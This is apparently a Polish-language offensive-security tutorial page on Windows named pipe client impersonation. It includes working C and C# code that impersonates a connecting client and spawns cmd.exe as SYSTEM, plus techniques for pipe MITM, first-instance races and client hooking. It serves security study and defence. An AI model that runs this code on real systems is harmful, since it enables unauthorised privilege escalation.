# <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>Podszywanie się pod klienta potoku nazwanego

{{#include ../../banners/hacktricks-training.md}}

Podszywanie się pod klienta potoku nazwanego jest mechanizmem lokalnego podniesienia uprawnień, który pozwala wątkowi serwera potoku nazwanego przyjąć kontekst zabezpieczeń łączącego się z nim klienta. W praktyce osoba atakująca, która może uruchamiać kod z uprawnieniem SeImpersonatePrivilege, może skłonić uprzywilejowanego klienta (np. usługę SYSTEM) do połączenia się z kontrolowanym przez nią potokiem, wywołać ImpersonateNamedPipeClient, skopiować uzyskany token do tokenu podstawowego i uruchomić proces jako klient (często NT AUTHORITY\SYSTEM).<sup>[[2]](#references)</sup>

Ta strona skupia się na podstawowej technice. Informacje o kompletnych łańcuchach exploitów, które skłaniają SYSTEM do połączenia się z Twoim potokiem, znajdziesz na stronach poświęconych rodzinie Potato, wskazanych poniżej.

## <span class="translation-source-anchor" id="tldr"></span>W skrócie
- Utwórz potok nazwany: \\.\pipe\<random> i poczekaj na połączenie.
- Skłonić uprzywilejowany komponent do połączenia się z nim (spooler/DCOM/EFSRPC itp.).
- Odczytać z potoku co najmniej jedną wiadomość, a następnie wywołać ImpersonateNamedPipeClient.
- Otworzyć token personifikacji bieżącego wątku, wywołać DuplicateTokenEx(TokenPrimary) i CreateProcessWithTokenW/CreateProcessAsUser, aby uzyskać proces SYSTEM.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="requirements-and-key-apis"></span>Wymagania i kluczowe interfejsy API
- Uprawnienia zazwyczaj wymagane od wywołującego procesu/wątku:
  - SeImpersonatePrivilege, aby pomyślnie podszyć się pod łączącego się klienta i użyć CreateProcessWithTokenW.
  - Alternatywnie, po podszyciu się pod SYSTEM można użyć CreateProcessAsUser, co może wymagać SeAssignPrimaryTokenPrivilege i SeIncreaseQuotaPrivilege (uprawnienia te są spełnione podczas podszywania się pod SYSTEM).
- Używane podstawowe interfejsy API:<sup>[[1]](#references)[[4]](#references)</sup>
  - Tworzenie nazwanej potoki / łączenie się z nazwanym potokiem
  - ReadFile/WriteFile (przed podszyciem się trzeba odczytać co najmniej jedną wiadomość)
  - ImpersonateNamedPipeClient i RevertToSelf
  - Otwieranie tokenu wątku, duplikowanie tokenu (TokenPrimary)
  - CreateProcessWithTokenW lub CreateProcessAsUser
- Poziom personifikacji: aby wykonywać przydatne działania lokalnie, klient musi zezwalać na SecurityImpersonation (ustawienie domyślne dla wielu lokalnych klientów RPC/potoków nazwanych). Klienci mogą obniżyć ten poziom, używając SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION podczas otwierania potoku.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="minimal-win32-workflow-c"></span>Minimalny przepływ pracy Win32 (C)
```c
// Minimal skeleton (no error handling hardening for brevity)
#include <windows.h>
#include <stdio.h>

int main(void) {
    LPCSTR pipe = "\\\\.\\pipe\\evil";
    HANDLE hPipe = CreateNamedPipeA(
        pipe,
        PIPE_ACCESS_DUPLEX,
        PIPE_TYPE_MESSAGE | PIPE_READMODE_MESSAGE | PIPE_WAIT,
        1, 0, 0, 0, NULL);

    if (hPipe == INVALID_HANDLE_VALUE) return 1;

    // Wait for privileged client to connect (see Triggers section)
    if (!ConnectNamedPipe(hPipe, NULL)) return 2;

    // Read at least one message before impersonation
    char buf[4]; DWORD rb = 0; ReadFile(hPipe, buf, sizeof(buf), &rb, NULL);

    // Impersonate the last message sender
    if (!ImpersonateNamedPipeClient(hPipe)) return 3; // ERROR_CANNOT_IMPERSONATE==1368

    // Extract and duplicate the impersonation token into a primary token
    HANDLE impTok = NULL, priTok = NULL;
    if (!OpenThreadToken(GetCurrentThread(), TOKEN_ALL_ACCESS, FALSE, &impTok)) return 4;
    if (!DuplicateTokenEx(impTok, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &priTok)) return 5;

    // Spawn as the client (often SYSTEM). CreateProcessWithTokenW requires SeImpersonatePrivilege.
    STARTUPINFOW si = { .cb = sizeof(si) }; PROCESS_INFORMATION pi = {0};
    if (!CreateProcessWithTokenW(priTok, LOGON_NETCREDENTIALS_ONLY,
                                 L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                                 0, NULL, NULL, &si, &pi)) {
        // Fallback: CreateProcessAsUser after you already impersonated SYSTEM
        CreateProcessAsUserW(priTok, L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                             NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);
    }

    RevertToSelf(); // Restore original context
    return 0;
}
```
Notes:
- Jeśli ImpersonateNamedPipeClient zwróci ERROR_CANNOT_IMPERSONATE (1368), upewnij się, że najpierw odczytano dane z potoku i że klient nie ograniczył personifikacji do poziomu Identification.
- Preferuj DuplicateTokenEx z poziomem SecurityImpersonation i TokenPrimary, aby utworzyć token podstawowy odpowiedni do tworzenia procesu.

## <span class="translation-source-anchor" id="net-quick-example"></span>Szybki przykład w .NET
W .NET obiekt NamedPipeServerStream może podszywać się pod klienta za pomocą RunAsClient. Po rozpoczęciu podszywania się skopiuj token wątku i utwórz proces.
```csharp
using System; using System.IO.Pipes; using System.Runtime.InteropServices; using System.Diagnostics;
class P {
  [DllImport("advapi32", SetLastError=true)] static extern bool OpenThreadToken(IntPtr t, uint a, bool o, out IntPtr h);
  [DllImport("advapi32", SetLastError=true)] static extern bool DuplicateTokenEx(IntPtr e, uint a, IntPtr sd, int il, int tt, out IntPtr p);
  [DllImport("advapi32", SetLastError=true, CharSet=CharSet.Unicode)] static extern bool CreateProcessWithTokenW(IntPtr hTok, int f, string app, string cmd, int c, IntPtr env, string cwd, ref ProcessStartInfo si, out Process pi);
  static void Main(){
    using var s = new NamedPipeServerStream("evil", PipeDirection.InOut, 1);
    s.WaitForConnection();
    // Ensure client sent something so the token is available
    s.RunAsClient(() => {
      IntPtr t; if(!OpenThreadToken(Process.GetCurrentProcess().Handle, 0xF01FF, false, out t)) return; // TOKEN_ALL_ACCESS
      IntPtr p; if(!DuplicateTokenEx(t, 0xF01FF, IntPtr.Zero, 2, 1, out p)) return; // SecurityImpersonation, TokenPrimary
      var psi = new ProcessStartInfo("C\\Windows\\System32\\cmd.exe");
      Process pi; CreateProcessWithTokenW(p, 2, null, null, 0, IntPtr.Zero, null, ref psi, out pi);
    });
  }
}
```

## <span class="translation-source-anchor" id="common-triggerscoercions-to-get-system-to-your-pipe"></span>Typowe wyzwalacze i sposoby wymuszania połączenia usługi SYSTEM z Twoim potokiem
Te techniki wymuszają połączenie uprzywilejowanych usług z Twoim potokiem nazwanym, dzięki czemu możesz się pod nie podszyć:
- Wyzwalacz RPC usługi buforu wydruku (PrintSpoofer)
- Warianty aktywacji DCOM i odbicia NTLM (RoguePotato/JuicyPotato[NG], GodPotato)
- Potoki EFSRPC (EfsPotato/SharpEfsPotato)

Szczegółowe informacje o użyciu i zgodności znajdziesz tutaj:

-
{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}
-
{{#ref}}
juicypotato.md
{{#endref}}

Jeśli potrzebujesz kompletnego przykładu tworzenia potoku i podszywania się pod klienta w celu uruchomienia procesu jako SYSTEM po wyzwoleniu usługi, zobacz:

-
{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}
-
{{#ref}}
service-triggers.md
{{#endref}}

## <span class="translation-source-anchor" id="named-pipe-ipc-abuse--mitm-acls-first-instance-races-client-hooking"></span>Nadużycia IPC z użyciem nazwanych potoków i MITM (ACL, wyścigi pierwszej instancji, przechwytywanie klienta)

Gdy uprzywilejowana usługa i proces o niskich uprawnieniach komunikują się przez `\\.\pipe\...`, traktuj potok jak każdą inną niezaufaną granicę IPC. Oprócz klasycznego podszywania się po stronie serwera słabe ACL potoku, niebezpieczne flagi tworzenia oraz decyzje klienta o zaufaniu mogą prowadzić do lokalnego podniesienia uprawnień.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-candidate-pipes-first"></span>Najpierw wylicz potencjalne potoki
- Szybko wyświetl listę potoków w PowerShellu: `Get-ChildItem \\.\pipe\`
- Narzędzie Sysinternals `pipelist64.exe` przydaje się do sprawdzania liczby instancji i potoków z jedną instancją.
- W pierwszej kolejności sprawdź nazwy używane przez usługi działające jako `SYSTEM`, zwłaszcza pomocnicze, aktualizatory, programy uruchamiające i pośredników interfejsu użytkownika.

### <span class="translation-source-anchor" id="mitm-via-permissive-dacls-and-extra-pipe-instances"></span>MITM przez zbyt liberalne DACL i dodatkowe instancje potoku
- Każdy proces, który może komunikować się z uprzywilejowanym serwerem, może już testować jego protokół i szukać uprzywilejowanych poleceń.<sup>[[7]](#references)</sup>
- Ciekawszy przypadek występuje, gdy DACL przyznaje uprawnienie `FILE_GENERIC_WRITE`/`GENERIC_WRITE` do obiektu potoku. W przypadku potoków nazwanych obejmuje ono pośrednio także uprawnienie `FILE_CREATE_PIPE_INSTANCE` (`FILE_APPEND_DATA` współdzieli ten sam bit), więc atakujący może utworzyć kolejną instancję serwera o tej samej nazwie.
- Ponieważ instancje są dopasowywane w kolejności FIFO, instancje utworzone przez atakującego i prawidłowe mogą być przeplatane: utwórz nieuczciwą instancję za pomocą `CreateNamedPipe`, a następnie otwórz potok o tej samej nazwie za pomocą `CreateFile` i poczekaj, aż prawdziwy klient połączy się z nieuczciwą instancją serwera.
- Rezultat: obserwowanie, modyfikowanie, przekazywanie dalej lub desynchronizowanie uprzywilejowanej komunikacji IPC bez konieczności przejęcia pierwotnego procesu serwera.

### <span class="translation-source-anchor" id="first-instance-race-on-pipe-security-descriptors"></span>Wyścig pierwszej instancji dotyczący deskryptorów zabezpieczeń potoku
- `lpSecurityAttributes` definiuje DACL tylko podczas tworzenia pierwszej instancji potoku o danej nazwie.<sup>[[4]](#references)[[7]](#references)</sup>
- Jeśli uprzywilejowana usługa uruchamia się z opóźnieniem i nie używa `FILE_FLAG_FIRST_PIPE_INSTANCE`, atakujący może wcześniej utworzyć potok o tej nazwie z liberalną DACL, a następnie pozwolić usłudze utworzyć kolejne instancje w kontekście zabezpieczeń wybranym przez atakującego.
- Zamienia to uruchamianie usługi w wyścig: przejmij pierwszą instancję, a następnie podłącz się do kolejnych klientów lub przeprowadź atak MITM, wykorzystując osłabioną listę ACL.
- Sposób ograniczenia ryzyka dla obrońców i kluczowy punkt do sprawdzenia przez atakujących: sprawdź, czy `CreateNamedPipe(..., dwOpenMode, ...)` zawiera `FILE_FLAG_FIRST_PIPE_INSTANCE`. Jeśli nie, sprawdź możliwość utworzenia potoku przed uruchomieniem usługi.

### <span class="translation-source-anchor" id="pidsignature-checks-are-hardening-not-a-boundary"></span>Kontrole PID/podpisu wzmacniają zabezpieczenia, ale nie stanowią granicy zaufania
- Niektóre produkty próbują ograniczać dostęp, sprawdzając `GetNamedPipeClientProcessId`, ścieżkę obrazu procesu lub podpis Authenticode klienta nawiązującego połączenie.<sup>[[7]](#references)</sup>
- Pomaga to tylko do momentu wstrzyknięcia kodu do zaufanego klienta: po wejściu do zaufanego procesu uzyskujesz dokładnie ten kontekst PID/obrazu/podpisu, którego oczekuje serwer.
- W przypadku aplikacji desktopowych o podzielonej architekturze łatwiej jest często instrumentować proces interfejsu lub pomocniczy o niższych uprawnieniach niż bezpośrednio atakować usługę `SYSTEM`.

### <span class="translation-source-anchor" id="hook-the-client-according-to-its-io-model"></span>Dopasuj przechwytywanie operacji klienta do modelu wejścia/wyjścia
- Synchroniczne operacje wejścia/wyjścia: przechwyć `NtWriteFile` przed wywołaniem systemowym, zanim zostanie użyty bufor, i sprawdź lub zmodyfikuj `NtReadFile` po jego zwróceniu.<sup>[[7]](#references)</sup>
- Nakładające się operacje wejścia/wyjścia: zapisz `OVERLAPPED`/`IoStatusBlock` widoczne w `NtReadFile`, a następnie sprawdź bufor po zakończeniu `GetOverlappedResult` lub odpowiedniego oczekiwania.
- Porty zakończeń: `GetQueuedCompletionStatus` wywołuje `NtRemoveIoCompletion`; zwrócony `ApcContext` wskazuje na `OVERLAPPED` użyty przez pierwotny odczyt — to właściwy punkt zaczepienia, by znaleźć wypełniony już bufor.
- Procedury zakończenia (`ReadFileEx`): procedura wywołania zwrotnego po zakończeniu jest dostarczana jako APC. Jeśli chcesz manipulować zwróconymi danymi lub wstrzykiwać syntetyczne odpowiedzi, przechwyć rzeczywistą procedurę wywołania zwrotnego po zakończeniu, a do własnego wstrzykiwania użyj jednargumentowego dyspozytora `QueueUserAPC`, który odtworzy 3 oczekiwane argumenty tej procedury.<sup>[[5]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="tooling-notes"></span>Uwagi dotyczące narzędzi
- [pipetap](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/) pośredniczy w ruchu nazwanych potoków za pomocą wstrzykniętej pomocniczej biblioteki DLL i udostępnia przepływ pracy przypominający Burp do edycji i ponownego odtwarzania.<sup>[[6]](#references)</sup>
- [thats_no_pipe](https://github.com/synacktiv/thats_no_pipe) wykorzystuje podejście oparte na Fridzie i skupia się na przechwytywaniu `NtReadFile`/`NtWriteFile` oraz opisanych wyżej punktach zaczepienia dla operacji asynchronicznych i zakończeń, a następnie przekazuje ruch do przepływu pracy edycji opartego na WebSocketach.<sup>[[7]](#references)[[8]](#references)</sup>

```bash
pip install pipetap
```

```python
import pipetap
client = pipetap.Client(("127.0.0.1", 47001))
client.write(b"OP\x00\x01...")
```

### <span class="translation-source-anchor" id="operational-considerations"></span>Zagadnienia operacyjne
- Nazwane potoki mają niewielkie opóźnienia; długie przerwy podczas edytowania buforów mogą zakleszczyć kruche usługi.<sup>[[7]](#references)</sup>
- Klienci korzystający z nakładających się operacji, portów zakończeń lub APC wymagają innych punktów przechwytywania niż proste przechwycenia `ReadFile`/`WriteFile`.
- Wstrzykiwanie kodu do zaufanego klienta jest łatwe do wykrycia i najlepiej ograniczyć je do tworzenia exploitów, analizy protokołów lub lokalnych testów fuzzingowych w laboratorium.

## <span class="translation-source-anchor" id="troubleshooting-and-gotchas"></span>Rozwiązywanie problemów i typowe pułapki
- Przed wywołaniem ImpersonateNamedPipeClient musisz odczytać co najmniej jedną wiadomość z potoku; w przeciwnym razie otrzymasz ERROR_CANNOT_IMPERSONATE (1368).<sup>[[1]](#references)</sup>
- Jeśli klient łączy się z użyciem SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION, serwer nie może w pełni przejąć jego tożsamości; sprawdź poziom podszywania tokenu za pomocą GetTokenInformation(TokenImpersonationLevel).<sup>[[3]](#references)</sup>
- Wywołujący musi mieć uprawnienie SeImpersonatePrivilege, aby użyć CreateProcessWithTokenW. Jeśli wywołanie kończy się błędem ERROR_PRIVILEGE_NOT_HELD (1314), użyj CreateProcessAsUser po wcześniejszym przejęciu tożsamości SYSTEM.
- Jeśli wzmacniasz zabezpieczenia potoku, upewnij się, że jego deskryptor zabezpieczeń zezwala docelowej usłudze na połączenie; domyślnie dostęp do potoków w \\.\pipe jest kontrolowany przez listę DACL serwera.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Windows: dokumentacja ImpersonateNamedPipeClient](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-impersonatenamedpipeclient)
- [2] [ired.team: eskalacja uprawnień przez nazwane potoki Windows](https://ired.team/offensive-security/privilege-escalation/windows-namedpipes-privilege-escalation)
- [3] [Microsoft: zabezpieczenia i prawa dostępu do nazwanych potoków](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-security-and-access-rights)
- [4] [Microsoft: funkcja CreateNamedPipe](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createnamedpipea)
- [5] [Microsoft: serwer nazwanego potoku z użyciem procedur zakończenia](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-server-using-completion-routines)
- [6] [pipetap – narzędzie proxy dla nazwanych potoków Windows](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/)
- [7] [Synacktiv: przechwytywanie nazwanych potoków Windows](https://www.synacktiv.com/en/publications/hooking-windows-named-pipes.html)
- [8] [Synacktiv: thats_no_pipe](https://github.com/synacktiv/thats_no_pipe)

{{#include ../../banners/hacktricks-training.md}}
